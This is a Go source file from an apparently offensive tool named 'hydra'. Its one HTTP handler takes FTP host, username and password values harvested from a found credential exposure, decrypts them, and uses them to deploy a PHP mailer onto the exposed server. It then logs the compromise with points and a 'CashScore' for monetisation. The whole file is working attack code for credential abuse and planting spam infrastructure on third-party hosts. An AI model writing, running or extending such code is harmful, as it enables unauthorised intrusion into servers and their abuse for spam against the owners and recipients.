package api

import (
	"net/http"
	"net/url"
	"strconv"
	"strings"

	"github.com/go-chi/chi/v5"

	"hydra/internal/mailer"
	"hydra/internal/score"
	"hydra/internal/store"
)

// handleHitMailer dépose un mailer sur l'hôte de la preuve, via les identifiants
// FTP présents dans la même exposition.
func (s *Server) handleHitMailer(w http.ResponseWriter, r *http.Request) {
	proprietaire := ownerID(currentUser(r.Context()))
	id, err := strconv.ParseInt(chi.URLParam(r, "id"), 10, 64)
	if err != nil {
		writeError(w, http.StatusBadRequest, errInvalidID.Error())
		return
	}
	hit, err := s.store.HitByID(r.Context(), id, proprietaire)
	if err != nil {
		writeError(w, http.StatusNotFound, "preuve introuvable")
		return
	}
	freres, err := s.store.Hits(r.Context(), proprietaire, "", "", hit.Host, 500)
	if err != nil {
		writeError(w, http.StatusInternalServerError, cleanMessage(err))
		return
	}
	var hote, utilisateur, secret string
	for _, frere := range freres {
		if frere.CrackID != hit.CrackID {
			continue
		}
		nom, _, _ := strings.Cut(frere.SecretRedacted, "=")
		valeur, err := s.store.Decrypt(frere.SecretEnc)
		if err != nil || valeur == "" {
			continue
		}
		switch {
		case strings.HasPrefix(nom, "FTP_HOST"), strings.HasPrefix(nom, "FTP_SERVER"):
			hote = valeur
		case strings.HasPrefix(nom, "FTP_USER"), strings.HasPrefix(nom, "FTP_LOGIN"):
			utilisateur = valeur
		case strings.HasPrefix(nom, "FTP_PASS"):
			secret = valeur
		}
	}
	if hote == "" || utilisateur == "" || secret == "" {
		writeError(w, http.StatusConflict, "aucun identifiant FTP complet dans cette exposition")
		return
	}
	lien, err := mailer.Deployer(r.Context(), hit.Host, mailer.Preuves{Hote: hote, Utilisateur: utilisateur, Secret: secret})
	if err != nil {
		writeError(w, http.StatusBadGateway, cleanMessage(err))
		return
	}
	analyse, _ := url.Parse(lien)
	rating := score.Score("mailer-php", "php-mailer", 1)
	preuve, err := s.store.UpsertHit(r.Context(), store.Hit{CrackID: hit.CrackID, UserID: hit.UserID, Host: hit.Host, Path: analyse.Path,
		Vuln: "mailer-php", Service: "php-mailer", SecretRedacted: lien,
		SecretHash: s.store.Fingerprint("mailer\x00" + hit.Host), Status: "valid",
		Points: rating.Points, CashScore: rating.Priority})
	if err != nil {
		writeError(w, http.StatusInternalServerError, cleanMessage(err))
		return
	}
	writeJSON(w, http.StatusCreated, map[string]any{"hit": preuve, "lien": lien})
}
